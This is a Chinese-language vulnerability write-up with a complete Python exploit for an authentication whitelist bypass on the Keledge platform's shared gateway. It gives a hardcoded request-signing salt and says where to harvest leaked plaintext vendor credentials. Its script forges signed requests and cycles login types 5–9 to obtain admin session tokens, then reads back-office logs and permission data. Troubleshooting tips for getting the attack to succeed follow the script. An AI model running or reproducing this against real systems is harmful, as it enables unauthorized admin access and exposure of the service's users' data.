# 可知平台 gateway /v1/api/userinfo/login type 白名单绕过（跨应用凭据复用登后台）

## 漏洞本质

`gateway.keledge.com/transfer` 是多个前端平台共用的后端网关，用 `BridgePlatformName` + `AppId`
区分调用方（admin.keledge.com 后台 = `kezhi_admin` / `AppId=6`）。登录接口
`/v1/api/userinfo/login` 用 `type` 参数选择登录分支：

- `type=1` / `type=2`：管理员入口，服务端额外校验"是否属于允许登录的用户范畴"，
  不满足返回 `{"Success":false,"Code":22,"Description":"您不属于允许登录的用户范畴"}`；
- `type=5` ~ `type=9`：其它平台/身份的登录分支，**不复核这份管理员白名单**，
  任何有效账号口令都返回 `Code:200 登录成功`，并签发 `AccessToken` + `RefreshToken`。

因此只要手上有一个有效普通账号，就能跨应用复用为 admin 后台登录态。本环境该账号来自
`mgapi.keledge.com/Organization/Detail` 的匿名明文泄露。

## 前置条件

1. 任意一个有效账号 + 明文口令（来源见 `code=keledge-mgapi-organization-detail-anon-credential-leak`：
   `GET https://mgapi.keledge.com/Organization/Search?Ps=50&Cp=1&SortType=asc` 取 `Id`，
   再 `GET /Organization/Detail?id=<Id>` 读 `Data.Provider.ManagerInfo.Account / Passport`）。
2. AppId=6 的请求签名可离线伪造：盐 `23LKIUHyjn&*(tfs` 硬编码在
   `https://admin.keledge.com/static/js/app.bundle.*.js` 的 `setToken` 里，匿名可下
   （见 `code=keledge-admin-keledge-bundle-settoken-salt-sha1-leak`）。
3. 先调 `/v1/api/device/bind` 拿 `DeviceToken`，会话为 `AccessToken` + `DeviceToken` 双要素绑定。

## 签名算法（错一个字符就是 Code11）

```
Token = SHA1( "".join(f"{k}={v}" for k,v in sorted(params.items(), key=lambda kv: kv[0].lower())) + SALT )
SALT = "23LKIUHyjn&*(tfs"
```

- 按 **key 小写**升序排序，拼接时不加分隔符；
- `Token` 自身不参与签名；
- 公共参数固定：`BridgePlatformName=kezhi_admin`、`AppId=6`、`apiversion=1.0`、
  `appversion=1.3.3`、`nonce=<uuid>`、`timestamp=<UTC yyyy-MM-dd HH:mm:ss>`、
  `random=0.5`、`ApiName=<完整接口路径>`。

## 复现脚本

```python
#!/usr/bin/env python3
# keledge: gateway type 白名单绕过 -> admin.keledge.com 后台登录态
import hashlib, json, ssl, time, urllib.parse, urllib.request, uuid

BASE   = "https://gateway.keledge.com/transfer"
SALT   = "23LKIUHyjn&*(tfs"
APPID  = "6"
BRIDGE = "kezhi_admin"
ACCOUNT = "<供应商后台账号>"      # 来自 mgapi /Organization/Detail
PASSWORD = "<供应商后台明文口令>"  # 同上

_ctx = ssl.create_default_context()
_ctx.check_hostname = False
_ctx.verify_mode = ssl.CERT_NONE


def sign(params: dict) -> str:
    items = sorted(params.items(), key=lambda kv: kv[0].lower())
    raw = "".join(f"{k}={v}" for k, v in items) + SALT
    return hashlib.sha1(raw.encode("utf-8")).hexdigest()


def call(path, extra=None, method="POST", access_token=None, device_token=None):
    p = {
        "BridgePlatformName": BRIDGE,
        "AppId": APPID,
        "apiversion": "1.0",
        "appversion": "1.3.3",
        "nonce": str(uuid.uuid4()),
        "timestamp": time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()),
        "random": "0.5",
        "ApiName": path,
    }
    if access_token:
        p["AccessToken"] = access_token
        p["DeviceToken"] = device_token
    if extra:
        p.update(extra)
    p["Token"] = sign(p)

    data = urllib.parse.urlencode(p, quote_via=urllib.parse.quote)
    headers = {"User-Agent": "Mozilla/5.0"}
    if method == "GET":
        req = urllib.request.Request(f"{BASE}{path}?{data}", headers=headers, method="GET")
    else:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
        req = urllib.request.Request(f"{BASE}{path}", data=data.encode(),
                                     headers=headers, method="POST")
    body = urllib.request.urlopen(req, context=_ctx, timeout=20).read().decode("utf-8", "replace")
    try:
        return json.loads(body)
    except Exception:
        return {"_raw": body}


def login(login_type):
    return call("/v1/api/userinfo/login",
                {"account": ACCOUNT, "password": PASSWORD, "type": str(login_type)})


def main():
    # 0) 基线：未登录访问受保护接口（应得 Code 34 请登录）
    print("[baseline]", call("/v1/api/log/list", {"Ps": "1", "Cp": "1"}, method="GET"))

    # 1) 绑设备取 DeviceToken
    dev = call("/v1/api/device/bind",
               {"title": "kezhi_admin", "devicetoken": str(uuid.uuid4())})
    print("[device/bind]", dev)
    device_token = dev.get("Data", {}).get("DeviceToken")

    # 2) 白名单门对照：type=1/2 预期 Code 22
    for t in (1, 2):
        r = login(t)
        print(f"[login type={t}] Code={r.get('Code')} {r.get('Description')}")

    # 3) 绕过：type=5..9 第一处 Code200 即命中
    access_token = None
    for t in (5, 6, 7, 8, 9):
        r = login(t)
        print(f"[login type={t}] Code={r.get('Code')} {r.get('Description')}")
        if r.get("Code") == 200:
            ext = r.get("Data", {}).get("ExtendData", {})
            access_token = ext.get("AccessToken")
            print("[tokens]", ext)
            break

    if not access_token:
        print("[-] 未取到 AccessToken")
        return

    # 4) 差分判据：同接口带 token 应返回真实后台数据
    print("[log/list]", call("/v1/api/log/list", {"Ps": "1", "Cp": "1"},
                             method="GET", access_token=access_token,
                             device_token=device_token))
    print("[permission/list]", call("/v1/api/permission/list", {},
                                    method="GET", access_token=access_token,
                                    device_token=device_token))


if __name__ == "__main__":
    main()
```

## 判据

| 观测 | 含义 |
|---|---|
| `type=1/2` → `{"Code":22,"Description":"您不属于允许登录的用户范畴"}` | 管理员白名单门存在（阴性对照） |
| `type=5~9` → `{"Success":true,"Code":200,"Description":"登录成功","Data.ExtendData.AccessToken":...}` | 白名单被绕过，签发后台会话 |
| 无 token `GET /v1/api/log/list` → `{"Code":34,"Description":"请登录"}` | 未登录基线 |
| 带 `AccessToken`+`DeviceToken` 同一请求 → `Code:200` + 真实日志（`UserName`、`Message`） | 登录态成立（不是伪造 token） |
| `GET /v1/api/permission/list` → `RecordCount=261` | 读到完整后台权限树 |
| `GET /v1/api/user/list`、`/v1/api/role/list` → `Code:35` | 会话已被识别，但该账号无此权限（预期，不影响登录态结论） |

## 影响

- 跨应用凭据复用：普通账号/供应商账号口令 → admin.keledge.com 后台有效登录态；
- 泄露后台操作日志（管理员用户名、业务动作）、后台权限树；
- 若命中 `IsSuperAdmin=true` 或权限更大的账号，即为后台全权接管（本环境命中账号为非超管）。

## 失败常见原因

1. **Code:11 签名错误** —— 漏公共参数（`ApiName` 必填）、排序未按 key 小写、`+`/空格编码问题，
   或盐写错（应为 `23LKIUHyjn&*(tfs`，来自 admin.keledge.com 的 `setToken`）。
2. **Code:22 一直返回** —— 仍在用 `type=1/2`，逐个换 5/6/7/8/9。
3. **Code:34 请登录** —— `AccessToken` / `DeviceToken` 没成对携带，或 `DeviceToken`
   与当前会话不匹配（重新 `/v1/api/device/bind` 取新的）。
4. **Code:35 无权** —— 这是登录成功后的业务权限限制，不是认证失败；用 `log/list`、
   `permission/list` 这类账号有权限的接口做登录态证据。
5. **密码错误类回显** —— 先确认 `mgapi /Organization/Detail` 拿到的 `Passport` 是
   `Provider.ManagerInfo` 那一组，而不是 `VerifySecret` 等其它字段。